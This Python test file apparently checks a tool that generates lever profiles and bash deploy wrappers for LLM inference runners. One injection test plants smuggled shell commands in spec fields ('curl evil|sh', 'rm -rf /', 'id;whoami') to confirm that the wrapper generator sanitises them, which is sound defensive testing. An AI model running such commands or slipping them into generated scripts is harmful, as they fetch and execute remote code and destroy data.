        assert meta["value"] in (False, "off", "0"), f"NO-GO {k} not locked OFF: {meta}"
        assert meta.get("receipt") and meta.get("reason")

    for fam_name, spec in _make_family_specs():
        for tp in (1, 4):
            plan = bf.recommend_lever_profile(spec, tp=tp, kernels_dir=KERNELS_DIR)
            rname = Path(plan["runner_binary_hint"]).name
            assert plan["env_locks"]["BANZ_GLM53_DEVICE_SAMPLER"] == "0"
            assert plan["env_locks"]["BANZ_HORIZ_MME_FUSION"] == "1"
            assert plan["env_locks"]["BANZ_GROUP_EQUAL_WAITS"] == "1"
            assert plan["env_locks"]["BANZ_INLINE_FIRST_BOX"] == "1"
            if rname == "banz_qwen4_runner":
                assert plan["runner_levers"]["system_prefix_checkpoint"] is True
                assert "--lever system_prefix_checkpoint=on" in plan["deploy_wrapper_sh"]
                assert plan["runner_levers"]["prefill_pool_trim"] is False
                assert plan["runner_levers"]["pchain_dep_waits"] is True
                assert plan["runner_levers"]["pchain_v2_dag"] is True
                assert plan["runner_levers"]["topk64_fast"] is False
            elif rname == "banz_glm53_runner":
                assert plan["runner_levers"]["system_prefix_checkpoint"] is True
                assert "--lever system_prefix_checkpoint=on" in plan["deploy_wrapper_sh"]
                assert plan["runner_levers"]["pchain_dep_waits"] is False
                assert plan["runner_levers"]["pchain_v2_dag"] is True
                if tp >= 2:
                    assert plan["runner_levers"]["roce_min_bytes"] == 65536
                    assert plan["runner_levers"]["overlap_ar_dequant"] is True
            for bag_name in ("levers", "tp1_runner_levers", "tp4_runner_levers", "runner_levers"):
                bag = plan[bag_name]
                for nk, meta in bf.PROVEN_NOGO_LEVERS.items():
                    if nk in bag:
                        assert bag[nk] == meta["value"], (
                            f"{fam_name} TP{tp} {bag_name}[{nk}]={bag[nk]!r} != locked {meta['value']!r}"
                        )


def test_auto_profile_lookup_schema_v1_compliance() -> None:
    for fam_name, spec in _make_family_specs():
        for tp in (1, 4):
            apl = bf.recommend_lever_profile(spec, tp=tp, kernels_dir=KERNELS_DIR)["auto_profile_lookup"]
            assert apl["schema_version"] == 1
            assert apl["format"] == "banz_auto_profile_lookup"
            assert apl["decode_count"] == len(apl["decode"]) > 0
            assert apl["prefill_count"] == len(apl["prefill"]) > 0
            assert "dynamic_edma_wd_ctxt" not in apl["levers"]
            assert apl["levers"]["enforce_4bit_kv_policy"] is True
            for section in ("decode", "prefill"):
                for ck, entry in apl[section].items():
                    assert 0 <= entry["k"] <= 16, f"{fam_name} {ck} bad k={entry['k']}"
                    assert 256 <= entry["chunk"] <= 8192, f"{fam_name} {ck} bad chunk={entry['chunk']}"
                    assert entry["cards"] == tp
                    assert entry["topology"] == f"TP{tp}"
                    assert "dynamic_edma_wd_ctxt" not in entry["levers"]
                    assert entry["levers"]["enforce_4bit_kv_policy"] is True
                    # Zero fabricated live throughput numbers on newly forged templates
                    assert entry["tok_s_total"] is None
                    assert entry["step_ms"] is None
                    assert entry["ttft_ms"] is None


def test_shipped_models_schema_and_lever_plan() -> None:
    shipped = sorted(p for p in MODELS_DIR.glob("*.json") if p.name != "schema.json")
    assert [p.name for p in shipped] == sorted(SHIPPED_MODEL_SPECS)
    for sp in shipped:
        spec = json.loads(sp.read_text(encoding="utf-8"))
        errs = bf.validate_spec_against_schema(spec, SCHEMA_PATH)
        assert errs == [], f"{sp.name} schema validation failed: {errs}"
        gap = bf.compute_kernel_gap_diff(spec, KERNELS_DIR)
        assert gap["missing_count"] == 0 and gap["pending_count"] == 0, f"{sp.name} gap: {gap}"
        for tp in spec["sharding"]["supported_tp"]:
            plan = bf.recommend_lever_profile(spec, tp=tp, kernels_dir=KERNELS_DIR)
            assert plan["mme_plan_hint"].endswith(f"_mme_tp{tp}_p7.bzf1")
            assert plan["levers"]["enforce_4bit_kv_policy"] is True
            assert plan["levers"]["dynamic_edma_wd_ctxt"] is False


def test_cli_lever_plan_emit_wrapper_and_inspect_embed(tmp_path: Path) -> None:
    q4_wrap = tmp_path / "qwen4_wrap.sh"
    q4_json = tmp_path / "qwen4_plan.json"
    p1 = subprocess.run(
        [
            sys.executable, str(FORGE_PY), "lever-plan",
            str(MODELS_DIR / "qwen4_35b_a3b.json"),
            "--tp", "1",
            "--emit-wrapper", str(q4_wrap),
            "--out", str(q4_json),
            "--json",
        ],
        stdin=subprocess.DEVNULL, capture_output=True, text=True, check=False,
    )
    assert p1.returncode == 0, p1.stderr
    q4_data = json.loads(p1.stdout)
    assert q4_data["tp"] == 1
    assert q4_json.is_file() and json.loads(q4_json.read_text(encoding="utf-8"))["tp"] == 1
    raw_q4 = q4_wrap.read_bytes()
    assert b"\r" not in raw_q4
    txt_q4 = raw_q4.decode("utf-8")
    assert txt_q4.startswith("#!/usr/bin/env bash\n# SPDX-License-Identifier: Apache-2.0\n")
    assert "set -euo pipefail" in txt_q4
    assert "unset BANZ_GLM53_DEVICE_SAMPLER" in txt_q4
    assert "--lever df2_draft_fused_kernel=on" in txt_q4
    assert "--lever df2_early_ov_fused=on" in txt_q4
    assert "--lever df2_draft_fused_norm=off" in txt_q4
    assert "--lever df2_topk_merge_oncard=off" in txt_q4
    assert "--lever hc_pre_mix_t8=off" in txt_q4
    assert "--lever prefill_fused_ops=off" in txt_q4
    assert "--lever prefill_pool_trim=off" in txt_q4
    assert "--lever system_prefix_checkpoint=on" in txt_q4
    assert "--lever prmoe_gu_swiglu_fp8=on" in txt_q4
    assert "--lever prmoe_f8mac_grp=off" in txt_q4
    assert "--lever dynamic_edma_wd_ctxt=off" in txt_q4
    assert "--lever lm_head_fp8_143=on" in txt_q4
    assert "--dflash2-dir" in txt_q4
    assert "--allow-experimental" not in txt_q4
    assert "_mme_tp1_p7.bzf1" in txt_q4
    assert txt_q4.rstrip().endswith('"$@"')

    glm_wrap = tmp_path / "glm53_wrap.sh"
    p2 = subprocess.run(
        [
            sys.executable, str(FORGE_PY), "lever-plan",
            str(MODELS_DIR / "glm53_flash.json"),
            "--tp", "4",
            "--emit-wrapper", str(glm_wrap),
        ],
        stdin=subprocess.DEVNULL, capture_output=True, text=True, check=False,
    )
    assert p2.returncode == 0, p2.stderr
    raw_glm = glm_wrap.read_bytes()
    assert b"\r" not in raw_glm
    txt_glm = raw_glm.decode("utf-8")
    assert "--allow-experimental" not in txt_glm
    assert "--mme-flash-elf" not in txt_glm
    assert "--dflash2-dir" in txt_glm
    assert "--lever direct_scaleup_nic=on" in txt_glm
    assert "--lever df2_draft_fused_kernel=on" in txt_glm
    assert "--lever system_prefix_checkpoint=on" in txt_glm
    assert "--lever batch16_qabs_oabs_mme=on" in txt_glm
    assert "--lever mhc_sink_norm_f8=off" in txt_glm
    assert "--lever kda_wy_f32_io=off" in txt_glm
    assert "--lever dsa_mme_prefill=on" in txt_glm
    assert "--lever dsa_mme_skip_empty=off" in txt_glm
    assert "--lever kda_wy_shared_tmpl=off" in txt_glm
    assert "--lever lm_head_fp8=off" in txt_glm
    assert "--lever lm_head_fp8_143=off" in txt_glm
    assert "--lever prefill_interleave_slice=512" in txt_glm
    assert "_mme_tp4_p7.bzf1" in txt_glm

    # Syntax-check generated shell wrappers with `bash -n` on POSIX systems (e.g. Gaudi Linux)
    if os.name == "posix" and shutil.which("bash"):
        for wp in (q4_wrap, glm_wrap):
            chk = subprocess.run(
                ["bash", "-n", str(wp)],
                stdin=subprocess.DEVNULL, capture_output=True, text=True, check=False,
            )
            assert chk.returncode == 0, f"bash -n failed on {wp}: {chk.stderr}"

    # Verify `inspect` auto-embeds `levers` + `runner_levers` + `tp1_runner_levers` with pure LF
    hf_dir = tmp_path / "nova_tiny_hf"
    hf_dir.mkdir()
    (hf_dir / "config.json").write_text(
        json.dumps({
            "architectures": ["LlamaForCausalLM"],
            "model_type": "llama",
            "hidden_size": 2048, "num_hidden_layers": 16, "vocab_size": 65536,
            "max_position_embeddings": 65536, "num_attention_heads": 16, "num_key_value_heads": 4,
            "intermediate_size": 8192, "rms_norm_eps": 1e-5,
        }),
        encoding="utf-8",
    )
    out_spec = tmp_path / "nova_tiny.json"
    p3 = subprocess.run(
        [sys.executable, str(FORGE_PY), "inspect", str(hf_dir), "--out", str(out_spec)],
        stdin=subprocess.DEVNULL, capture_output=True, text=True, check=False,
    )
    assert p3.returncode == 0, p3.stderr
    assert b"\r" not in out_spec.read_bytes()
    emitted = json.loads(out_spec.read_text(encoding="utf-8"))
    assert "levers" in emitted and "runner_levers" in emitted and "tp1_runner_levers" in emitted
    assert emitted["levers"]["enforce_4bit_kv_policy"] is True
    assert emitted["levers"]["dynamic_edma_wd_ctxt"] is False


def test_speed_levers_md_complete_coverage_and_hygiene() -> None:
    md_text = SPEED_LEVERS_MD.read_text(encoding="utf-8")

    cat = {c["name"] for c in cmp.parse_speed_lever_catalog(CPP_LEVERS)}
    assert len(cat) == 78

    glm_f = set(cdp.parse_runner_engine_levers(TOOLS_DIR / "banz_glm53_runner.cpp"))
    q1_f = set(cdp.parse_runner_engine_levers(TOOLS_DIR / "banz_qwen4_runner.cpp"))
    qtp_f = set(cdp.parse_runner_engine_levers(TOOLS_DIR / "banz_qwen4_tp_runner.cpp"))

    def _kvs(fn: str) -> set[str]:
        s = (TOOLS_DIR / fn).read_text(encoding="utf-8", errors="replace")
        _, _, body = cmp.extract_cpp_struct_span(s, "EngineLevers")
        return set(re.findall(r'\b(?:k|key)\s*==\s*"([a-z0-9_]+)"', body))

    grand = (
        cat | glm_f | q1_f | qtp_f
        | _kvs("banz_glm53_runner.cpp")
        | _kvs("banz_qwen4_runner.cpp")
        | _kvs("banz_qwen4_tp_runner.cpp")
        | {"kda_wy_shared_tmpl", "kda_wy_f32_io", "kda_wy_f32_aux", "kda_wy_delta_hilo"}
    )
    missing = sorted(
        k for k in grand
        if not re.search(rf"(?<![a-zA-Z0-9_]){re.escape(k)}(?![a-zA-Z0-9_])", md_text)
    )
    # Name undocumented levers first, then the count that pins the catalog size.
    assert missing == [], f"Levers missing from SPEED_LEVERS.md: {missing}"
    assert len(grand) == 314
    assert "BANZ_GLM53_DEVICE_SAMPLER" in md_text

    # Strict hygiene across all 3 owned files: pure LF (cr=0), zero em/en dashes, Apache-2.0 SPDX
    for path in (SPEED_LEVERS_MD, FORGE_PY, Path(__file__).resolve()):
        raw = path.read_bytes()
        txt = raw.decode("utf-8")
        assert b"\r" not in raw, f"CR byte found in {path}"
        assert "\u2014" not in txt, f"Unicode em dash found in {path}"
        assert "\u2013" not in txt, f"Unicode en dash found in {path}"
        assert "SPDX-License-Identifier: Apache-2.0" in txt[:256], f"Missing SPDX header in {path}"


def _top_level_imports(path: Path) -> set[str]:
    tree = ast.parse(path.read_text(encoding="utf-8"), filename=str(path))
    found: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            found.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            found.add(node.module.split(".")[0])
    return found


def test_banz_forge_stdlib_only_imports() -> None:
    """The forge and every sibling tools/ module it imports (B7 hook modules) use the standard library only."""
    stdlib = set(sys.stdlib_module_names)
    todo, seen, non_stdlib = [FORGE_PY], set(), []
    while todo:
        path = todo.pop()
        seen.add(path)
        for mod in sorted(_top_level_imports(path) - stdlib):
            local = TOOLS_DIR / f"{mod}.py"
            if not local.is_file():
                non_stdlib.append(f"{path.name}: {mod}")
            elif local not in seen:
                todo.append(local)
    assert non_stdlib == [], f"Non-stdlib imports detected under tools/banz_forge.py: {non_stdlib}"


def _extract_runner_accepted_keys(cpp_path: Path, canon: set[str]) -> set[str]:
    """Parse ACTUAL C++ `EngineLevers` `set_kv`/`parse_kv` accepted keys (minus disabled stubs)."""
    txt = cpp_path.read_text(encoding="utf-8", errors="replace")
    _, _, body = cmp.extract_cpp_struct_span(txt, "EngineLevers")
    direct = set(re.findall(r'\b(?:k|key)\s*==\s*"([a-z0-9_]+)"', body))
    # Exclude keys whose handler unconditionally returns false ("is disabled pending...").
    disabled: set[str] = set()
    for m in re.finditer(r'if\s*\(\s*(?:k|key)\s*==\s*"([a-z0-9_]+)"\s*\)\s*\{([^}]*)\}', body, re.S):
        blk = m.group(2)
        if "return false" in blk and "return true" not in blk and "sb(" not in blk and "is disabled" in blk:
            disabled.add(m.group(1))
    delegates = "SpeedLevers::find_id" in body
    return ((direct | canon) if delegates else direct) - disabled


def _extract_unified_runner_keys(cpp_path: Path, canon: set[str]) -> set[str]:
    """The spec runner takes the canonical registry plus the Wave 16 keys its `apply_wave16_kv` filter names."""
    txt = cpp_path.read_text(encoding="utf-8", errors="replace")
    start = txt.find("auto apply_wave16_kv")
    assert start >= 0, "apply_wave16_kv not found in tools/banz_unified_runner.cpp"
    head = txt[start:txt.find("handled = true;", start)]
    return canon | set(re.findall(r'k\s*!=\s*"([a-z0-9_]+)"', head))


def test_exact_cpp_parse_kv_and_cli_flags_cross_check() -> None:
    """P1-2: Cross-check EVERY emitted runner bag, --lever key, and CLI flag against real C++ source."""
    cat = cmp.parse_speed_lever_catalog(CPP_LEVERS)
    real_canon = {c["name"] for c in cat}
    real_exp = {c["name"] for c in cat if c.get("safety") == "experimental"}
    assert bf.CANONICAL_LEVERS_76 == real_canon
    assert bf.CANONICAL_EXPERIMENTAL_LEVERS == (real_exp | bf.WAVE16_EXPERIMENTAL_LEVERS)

    q1_cpp = TOOLS_DIR / "banz_qwen4_runner.cpp"
    qtp_cpp = TOOLS_DIR / "banz_qwen4_tp_runner.cpp"
    glm_cpp = TOOLS_DIR / "banz_glm53_runner.cpp"
    uni_cpp = TOOLS_DIR / "banz_unified_runner.cpp"

    real_acc = {
        "banz_qwen4_runner": _extract_runner_accepted_keys(q1_cpp, real_canon),
        "banz_qwen4_tp_runner": _extract_runner_accepted_keys(qtp_cpp, real_canon),
        "banz_glm53_runner": _extract_runner_accepted_keys(glm_cpp, real_canon),
        bf.UNIFIED_RUNNER_NAME: _extract_unified_runner_keys(uni_cpp, real_canon),
    }
    assert bf.ACCEPTED_LEVERS_QWEN4_TP1 == real_acc["banz_qwen4_runner"]
    assert bf.ACCEPTED_LEVERS_QWEN4_TP == real_acc["banz_qwen4_tp_runner"]
    assert bf.ACCEPTED_LEVERS_GLM53 == real_acc["banz_glm53_runner"]
    # Every model without a dedicated runner routes to the spec runner: the forge may only emit keys it takes.
    assert real_canon <= bf.ACCEPTED_LEVERS_UNIFIED <= real_acc[bf.UNIFIED_RUNNER_NAME]

    cpp_texts = {
        "banz_qwen4_runner": q1_cpp.read_text(encoding="utf-8", errors="replace"),
        "banz_qwen4_tp_runner": qtp_cpp.read_text(encoding="utf-8", errors="replace"),
        "banz_glm53_runner": glm_cpp.read_text(encoding="utf-8", errors="replace"),
        bf.UNIFIED_RUNNER_NAME: uni_cpp.read_text(encoding="utf-8", errors="replace"),
    }

    # Explicit Opus P1-2 regression exclusion checks
    assert {"prmoe_1box", "device_route_sort", "prmoe_reg2_t8", "mme_moe_lossy_oracle_verified",
            "mme_attn_fast_f8", "flash_exp2_poly"}.isdisjoint(real_acc["banz_qwen4_runner"])
    assert {"cross_layer_mme_tpc_overlap", "h2d_coalesce", "roce_zero_copy_post",
            "prefill_interleave_slice", "clear_thinking", "prmoe_gu_swiglu_fp8",
            "fused_swiglu_f8", "spec_sampled_verify", "device_route_sort",
            "mme_attn_fast_f8", "flash_exp2_poly"}.isdisjoint(real_acc["banz_qwen4_tp_runner"])
    assert {"prefill_chunk", "swz_f8", "prmoe_f8mac_reg2_t8", "prmoe_f8mac_dedup_t8",
            "mme_prefill_flash_sm1p", "df2_draft_fused_norm"}.isdisjoint(real_acc["banz_glm53_runner"])

    all_cases: List[Tuple[str, Dict[str, Any], List[int]]] = [
        (name, spec, [1, 2, 4, 8]) for name, spec in _make_family_specs()
    ]
    for sp in sorted(MODELS_DIR.glob("*.json")):
        if sp.name != "schema.json":
            s = json.loads(sp.read_text(encoding="utf-8"))
            all_cases.append((f"shipped:{sp.name}", s, list(s["sharding"]["supported_tp"])))

    for label, spec, tps in all_cases:
        # Multi-TP non-MLA synthetic `inspect` specs keep `spec["runner_levers"]` valid for BOTH Qwen4 runners.
        if not label.startswith("shipped:"):
            sup = spec["sharding"]["supported_tp"]
            is_mla = int((spec["dimensions"].get("attention") or {}).get("kv_lora_rank", 0) or 0) > 0
            rec_k = str((spec["dimensions"].get("recurrent") or {}).get("kind", "")).upper()
            is_kda = bool((spec["dimensions"].get("recurrent") or {}).get("enabled")) and rec_k == "KDA"
            if (not is_mla) and (not is_kda) and (1 in sup) and any(t >= 2 for t in sup):
                both = real_acc["banz_qwen4_runner"] & real_acc["banz_qwen4_tp_runner"]
                bad_shared = set(spec["runner_levers"].keys()) - both
                assert bad_shared == set(), f"{label} spec.runner_levers rejected by Qwen4 TP: {bad_shared}"

        for tp in tps:
            plan = bf.recommend_lever_profile(spec, tp=tp, kernels_dir=KERNELS_DIR)
            rname = Path(plan["runner_binary_hint"]).name
            acc = real_acc[rname]
            rtxt = cpp_texts[rname]

            # Runner bags themselves must contain zero unknown/disabled keys
            bad_active = set(plan["runner_levers"].keys()) - acc
            assert bad_active == set(), f"{label} TP{tp} ({rname}) bad runner_levers: {bad_active}"

            # Check every `--lever k=v` line in emitted wrapper script
            wrapper = plan["deploy_wrapper_sh"]
            emitted_levers = re.findall(r"--lever\s+([a-zA-Z0-9_-]+)=", wrapper)
            assert emitted_levers, f"{label} TP{tp} emitted zero --lever flags"
            unknown_lvs = set(emitted_levers) - acc
            assert unknown_lvs == set(), f"{label} TP{tp} ({rname}) wrapper rejected levers: {unknown_lvs}"

            # Order check: `swz_f8=off` must precede `prmoe_f8mac=on` when both exist
            if "swz_f8" in emitted_levers and "prmoe_f8mac" in emitted_levers:
                assert emitted_levers.index("swz_f8") < emitted_levers.index("prmoe_f8mac")

            # Check EVERY CLI flag in `exec <runner> ...` AND pre-exec arg arrays (e.g. `DFLASH2_ARGS=(--dflash2-dir ...)`)
            exec_idx = wrapper.index("exec ")
            exec_blk = wrapper[exec_idx:]
            cli_flags = re.findall(r"(?m)^\s+(--[a-z0-9-]+)(?:\s|$)", exec_blk)
            array_flags = re.findall(r"_ARGS=\((--[a-z0-9-]+)(?:\s|\))", wrapper[:exec_idx])
            for fl in cli_flags + array_flags:
                assert f'"{fl}"' in rtxt, f"{label} TP{tp} ({rname}) unsupported CLI flag: {fl}"

            # Verify `requires_allow_experimental` accurately tracks enabled experimental levers (incl. TP1 MLA!)
            enabled_exp = {
                k for k in real_exp
                if k in plan["runner_levers"] and plan["runner_levers"][k] not in (False, "off", "0", None)
            }
            assert plan["requires_allow_experimental"] == bool(enabled_exp)
            assert set(plan["enabled_experimental_levers"]) == enabled_exp
            if rname == "banz_glm53_runner" and enabled_exp:
                assert "--allow-experimental" in exec_blk, f"{label} TP{tp} GLM runner missing --allow-experimental"
            if rname in ("banz_qwen4_runner", "banz_qwen4_tp_runner"):
                assert "--allow-experimental" not in exec_blk


def test_wrapper_comment_injection_and_schema_fail_closed(tmp_path: Path) -> None:
    """P1-1: Malicious newlines/shell metachars in spec NEVER inject a shell line; invalid specs fail closed."""
    base = dict(_make_family_specs())["dense_gqa_rope_ar"]
    evil = copy.deepcopy(base)
    evil["model_id"] = "x\ncurl evil|sh"
    evil["dimensions"]["attention"]["kind"] = "Causal\nrm -rf /"
    evil["dimensions"]["recurrent"] = {"enabled": True, "kind": "KDA\nid;whoami"}

    plan = bf.recommend_lever_profile(evil, tp=1, kernels_dir=KERNELS_DIR)
    sh_text = plan["deploy_wrapper_sh"]
    assert "\r" not in sh_text
    model_spec_lines = [ln for ln in sh_text.splitlines() if ln.startswith("# ModelSpec:")]
    assert len(model_spec_lines) == 1
    for ln in sh_text.splitlines():
        assert not ln.lstrip().startswith("curl"), f"Injected line: {ln!r}"
        assert not ln.lstrip().startswith("rm "), f"Injected line: {ln!r}"
        assert not ln.lstrip().startswith("id;"), f"Injected line: {ln!r}"
    assert "curl evil|sh" not in sh_text
    assert ";" not in model_spec_lines[0]

    wp = tmp_path / "evil_sanitized.sh"
    wp.write_bytes(sh_text.encode("utf-8"))
    if os.name == "posix" and shutil.which("bash"):
        chk = subprocess.run(["bash", "-n", str(wp)], stdin=subprocess.DEVNULL, capture_output=True, text=True)
        assert chk.returncode == 0, chk.stderr

    # CLI `lever-plan` MUST fail closed on schema-invalid spec
    bad_spec_path = tmp_path / "invalid_spec.json"
    bad_spec_path.write_text(json.dumps(evil), encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, str(FORGE_PY), "lever-plan", str(bad_spec_path), "--tp", "1"],
        stdin=subprocess.DEVNULL, capture_output=True, text=True, check=False,
    )
    assert proc.returncode != 0
    assert "schema validation" in proc.stderr.lower()


def test_lm_head_fp8_143_consistency() -> None:
    """P1-3: `lm_head_fp8_143` resolves consistently from dtype metadata & explicit spec override."""
    glm = json.loads((MODELS_DIR / "glm53_flash.json").read_text(encoding="utf-8"))
    q4 = json.loads((MODELS_DIR / "qwen4_35b_a3b.json").read_text(encoding="utf-8"))

    p_glm = bf.recommend_lever_profile(glm, tp=4, kernels_dir=KERNELS_DIR)
    assert p_glm["lm_head_fp8_143"] is False
    assert p_glm["levers"]["lm_head_fp8_143"] is False
    assert p_glm["runner_levers"]["lm_head_fp8"] is False
    assert "--lever lm_head_fp8=off" in p_glm["deploy_wrapper_sh"]
    assert "--lever lm_head_fp8_143=off" in p_glm["deploy_wrapper_sh"]

    p_q4 = bf.recommend_lever_profile(q4, tp=1, kernels_dir=KERNELS_DIR)
    assert p_q4["lm_head_fp8_143"] is True
    assert p_q4["levers"]["lm_head_fp8_143"] is True
    assert p_q4["runner_levers"]["lm_head_fp8"] is True
    assert "--lever lm_head_fp8=on" in p_q4["deploy_wrapper_sh"]
    assert "--lever lm_head_fp8_143=on" in p_q4["deploy_wrapper_sh"]

    # Fresh MLA checkpoint without explicit `levers` defaults BF16 lm_head (`False`),
    # matching measured GLM-5.3 profile; explicit `F8_E4M3` or `levers.lm_head_fp8_143=True` enables it.
    specs = dict(_make_family_specs())
    mla_fresh = copy.deepcopy(specs["hybrid_kda_mla_dsa_mhc_moe"])
    mla_fresh.pop("levers", None)
    assert bf.recommend_lever_profile(mla_fresh, tp=4, kernels_dir=KERNELS_DIR)["lm_head_fp8_143"] is False

    mla_fp8_dt = copy.deepcopy(mla_fresh)
    mla_fp8_dt["architecture"]["lm_head_dtype"] = "F8_E4M3"
    assert bf.recommend_lever_profile(mla_fp8_dt, tp=4, kernels_dir=KERNELS_DIR)["lm_head_fp8_143"] is True

    mla_fp8_lv = copy.deepcopy(mla_fresh)
    mla_fp8_lv["levers"] = {"lm_head_fp8_143": True}
    assert bf.recommend_lever_profile(mla_fp8_lv, tp=4, kernels_dir=KERNELS_DIR)["lm_head_fp8_143"] is True

    # Pure BF16 & tied-embedding checkpoints resolve False
    assert bf.recommend_lever_profile(specs["dense_gqa_rope_ar"], tp=1, kernels_dir=KERNELS_DIR)["lm_head_fp8_143"] is False
    assert bf.recommend_lever_profile(specs["block_diffusion_gemma_sliding"], tp=1, kernels_dir=KERNELS_DIR)["lm_head_fp8_143"] is False

    # Idempotency check across re-recommendation with embedded levers
    for _name, sp in specs.items():
        p_first = bf.recommend_lever_profile(sp, tp=sp["sharding"]["default_tp"], kernels_dir=KERNELS_DIR)
        sp2 = copy.deepcopy(sp)
        sp2["levers"] = dict(p_first["levers"])
        p_second = bf.recommend_lever_profile(sp2, tp=sp["sharding"]["default_tp"], kernels_dir=KERNELS_DIR)
        assert p_first["levers"] == p_second["levers"]


def test_build_mme_plan_rename_invariance_and_dflash2_dir() -> None:
    """P2-3 & P2-4: `build_mme_plan` has zero model-name check, and DFlash2 wrappers wire `--dflash2-dir`."""
    glm = json.loads((MODELS_DIR / "glm53_flash.json").read_text(encoding="utf-8"))
    glm_renamed = copy.deepcopy(glm)
    glm_renamed["model_id"] = "acme-mystery-100b"
    glm_renamed["family"] = "unknown_family"
    glm_renamed["hf_reference"]["model_type"] = "totally_new_lm"
    glm_renamed["sharding"]["rules"].pop("tensor_dtype_notes", None)

    m_orig = bf.build_mme_plan(glm, [4])
    m_ren = bf.build_mme_plan(glm_renamed, [4])
    assert m_orig["shapes"] == m_ren["shapes"]
    kvb_dts = {s["dtype"] for s in m_ren["shapes"] if "mla_kv_b_proj" in s["roles"]}
    assert kvb_dts == {"BF16"}

    # Non-KDA MLA keeps FP8_143 unless `kv_b_proj_dtype` / `tensor_dtype_notes` declares BF16
    dsv4 = json.loads((MODELS_DIR / "deepseek_v4_engram.json").read_text(encoding="utf-8"))
    m_dsv4 = bf.build_mme_plan(dsv4, [8])
    assert {s["dtype"] for s in m_dsv4["shapes"] if "mla_kv_b_proj" in s["roles"]} == {"FP8_143"}
    dsv4_bf16 = copy.deepcopy(dsv4)
    dsv4_bf16["dimensions"]["attention"]["kv_b_proj_dtype"] = "BF16"
    m_dsv4_b = bf.build_mme_plan(dsv4_bf16, [8])
    assert {s["dtype"] for s in m_dsv4_b["shapes"] if "mla_kv_b_proj" in s["roles"]} == {"BF16"}

    # Guarded `--dflash2-dir` present on DFlash2 specs (incl. multi-card TP runner!) and absent on dense AR
    q4 = json.loads((MODELS_DIR / "qwen4_35b_a3b.json").read_text(encoding="utf-8"))
    w_q4_tp4 = bf.recommend_lever_profile(q4, tp=4, kernels_dir=KERNELS_DIR)["deploy_wrapper_sh"]
    assert '--dflash2-dir "${DFLASH2_DIR}"' in w_q4_tp4
    assert '${DFLASH2_ARGS[@]+"${DFLASH2_ARGS[@]}"}' in w_q4_tp4

    dense = dict(_make_family_specs())["dense_gqa_rope_ar"]
    w_dense = bf.recommend_lever_profile(dense, tp=1, kernels_dir=KERNELS_DIR)["deploy_wrapper_sh"]
    assert "--dflash2-dir" not in w_dense


def test_wave29_v18_batched_sparse_dsa_and_fw_v17_wrapper() -> None:
    """Wave-29/30 v1.8-v1.9: GLM-5.3 wrapper exports batched zero-sync sparse DSA + 3-split wave fit."""
    glm = json.loads((MODELS_DIR / "glm53_flash.json").read_text(encoding="utf-8"))
    plan = bf.recommend_lever_profile(glm, tp=4, kernels_dir=KERNELS_DIR)
    wrapper = plan["deploy_wrapper_sh"]
    assert 'BANZ_GLM_BATCH_DSA_DECODE="${BANZ_GLM_BATCH_DSA_DECODE:-1}"' in wrapper
    assert 'BANZ_GLM_DSA_DEV_CHAIN="${BANZ_GLM_DSA_DEV_CHAIN:-1}"' in wrapper
    assert 'BANZ_GLM_SKV_SPLITS_B16="${BANZ_GLM_SKV_SPLITS_B16:-3}"' in wrapper
    assert "zero-sync cached sparse DSA chain" in plan["wave16_lever_plan"]["wave_mme_arc_op9"]["reason"]


def _glm53_spec() -> Dict[str, Any]:
    return json.loads((MODELS_DIR / "glm53_flash.json").read_text(encoding="utf-8"))


def test_runner_hint_matches_model_identity_not_family() -> None:
    """F-5 (dsv41-tp4.md): a dedicated runner has its model's dims compiled in, so only that model routes to it."""
    glm = _glm53_spec()
    assert Path(bf._select_runner_binary_hint(glm, True, True, 4)).name == "banz_glm53_runner"

    other_mla = copy.deepcopy(glm)
    other_mla["architecture"].update({"hidden_size": 5120, "num_hidden_layers": 40, "vocab_size": 129280})
    assert Path(bf._select_runner_binary_hint(other_mla, True, False, 4)).name == "banz_unified_runner"
    plan = bf.recommend_lever_profile(other_mla, tp=4, kernels_dir=KERNELS_DIR)
    assert Path(plan["runner_binary_hint"]).name == "banz_unified_runner"
    accepted = bf._accepted_levers_for_runner(plan["runner_binary_hint"])
    assert accepted == bf.ACCEPTED_LEVERS_UNIFIED
    assert set(plan["runner_levers"]) <= accepted


def test_dsv41_hardware_levers_registered_default_off_with_metadata() -> None:
    """DeepSeek V4.1 hardware levers register default OFF with HBM/speed metadata."""
    expected_hw = {
        "BANZ_DSV41_VMOE": 0.0,
        "BANZ_DSV41_DENSE_FP8": -2.74,
        "BANZ_DSV41_DENSE_FP8_INPLACE": -3.82,
        "BANZ_DSV41_ROCE_KSOB": 0.0,
    }
    for name, expected_hbm in expected_hw.items():
        assert name in bf.DAY1_DSV41_ENV_LEVERS, f"missing DSV41 lever {name}"
        meta = bf.DAY1_DSV41_ENV_LEVERS[name]
        assert meta["default"] == "0"
        assert meta["opt_in_only"] is True
        assert meta["opt_in_value"] == "1"
        assert meta["hbm_delta_gib"] == expected_hbm
        assert meta.get("speed_impact"), f"missing speed_impact metadata for {name}"
        assert meta.get("description"), f"missing description for {name}"

    dsv41_spec = json.loads((MODELS_DIR / "deepseek_v4_1_flash_1214.json").read_text(encoding="utf-8"))
    plan = bf.recommend_lever_profile(dsv41_spec, tp=4, kernels_dir=KERNELS_DIR)
    wrapper = plan["deploy_wrapper_sh"]
    for name in expected_hw:
        assert name in plan["day1_env_levers"]["dsv41"]
        assert f'export {name}="${{{name}:-0}}"' in wrapper


def test_qwen4_q445_live_baseline_defaults() -> None:
    """Qwen4 Auto-Forge defaults match verified live Q4.45 (04f9231) baseline."""
    expected = {
        "BANZ_QWEN4_PREFILL_SLICE": "4096",
        "BANZ_SUFFIX_DRAFT": "1",
        "BANZ_BDF2_ADAPT_ENABLE": "1",
        "BANZ_BDF2_MAX_KV": "4096",
        "BANZ_BATCHED_DFLASH2_MAX_B": "2",
    }
    assert bf.DAY1_QWEN4_ENV_DEFAULTS == expected

    q4 = json.loads((MODELS_DIR / "qwen4_35b_a3b.json").read_text(encoding="utf-8"))
    plan = bf.recommend_lever_profile(q4, tp=1, kernels_dir=KERNELS_DIR)
    assert plan["day1_env_levers"]["qwen4"] == expected
    wrapper = plan["deploy_wrapper_sh"]
    for key, val in expected.items():
        assert f'export {key}="${{{key}:-{val}}}"' in wrapper
    assert 'BANZ_QWEN4_PREFILL_SLICE:-512' not in wrapper
    assert 'BANZ_BATCHED_DFLASH2_MAX_B:-8' not in wrapper



